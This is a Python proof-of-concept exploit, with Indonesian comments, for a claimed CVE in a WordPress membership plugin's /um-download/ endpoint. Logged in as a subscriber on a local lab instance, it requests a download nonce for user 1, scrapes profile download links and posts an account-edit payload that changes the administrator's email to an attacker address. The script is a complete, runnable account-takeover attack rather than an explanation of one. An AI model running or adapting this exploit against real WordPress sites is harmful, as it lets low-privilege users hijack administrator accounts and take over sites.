"""CVE-2026-96451: subscriber mengubah email admin via identity confusion di /um-download/."""
import http.cookiejar, re, sys, urllib.error, urllib.parse, urllib.request

B = "http://127.0.0.1:8095"


def login(user, pw):
    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    op.addheaders = [("User-Agent", "Mozilla/5.0")]
    op.open(B + "/wp-login.php", timeout=20)
    op.open(B + "/wp-login.php", data=urllib.parse.urlencode({
        "log": user, "pwd": pw, "wp-submit": "Log In",
        "redirect_to": B + "/wp-admin/", "testcookie": "1"}).encode(), timeout=25)
    return op, "; ".join(f"{c.name}={c.value}" for c in cj)


def post(op, path, fields, ck, referer=None):
    req = urllib.request.Request(B + path, data=urllib.parse.urlencode(fields).encode(),
                                 method="POST")
    req.add_header("Cookie", ck)
    req.add_header("User-Agent", "Mozilla/5.0")
    req.add_header("Referer", referer or B + "/account/")
    req.add_header("Origin", B)
    try:
        r = op.open(req, timeout=25)
        return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


op, ck = login("sub1", "subpass1")
print("sub cookie ok:", "wordpress_logged_in" in ck)

# minta nonce user 1 untuk form 4
st, body = post(op, "/wp-admin/admin-ajax.php",
                {"action": "um_get_download_nonce", "form_id": 4, "field": "lab_file", "user": 1}, ck)
print("nonce ajax:", st, body[:160])

# nonce dibuat dengan wp_create_nonce(user_id . form_id . 'um-download-nonce') => butuh server-side
# ambil lewat halaman profil user 1 bila terlihat
st2, prof = post(op, "/?page_id=5", {}, ck)
m = re.findall(r"/um-download/(\d+)/([^/]+)/(\d+)/([a-z0-9]+)", prof)
print("links:", m[:3])

# bypass: kirim ke um-download user=1 + akun submit
if m:
    form, field, uid, nonce = m[0]
    payload = {
        "_um_account": "1", "um_action": "edit", "form_id": form,
        "user_email": "attacker-96451@lab.local",
        "um_account_nonce": "",
    }
    st3, r3 = post(op, f"/um-download/{form}/{field}/{uid}/{nonce}/", payload, ck)
    print("bypass:", st3, len(r3), r3[:200])
